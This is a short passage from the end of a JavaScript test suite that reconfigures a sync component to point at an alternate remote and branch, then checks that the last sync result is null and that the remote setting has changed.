			a.sync.configure({ remote: `${remote}-other`, branch: "main", excluded: [] });
			return read();
		};
		expect((await a.sync.sync()).last).toBeNull();
		expect(a.sync.answer().settings.remote).toBe(`${remote}-other`);
	});
});
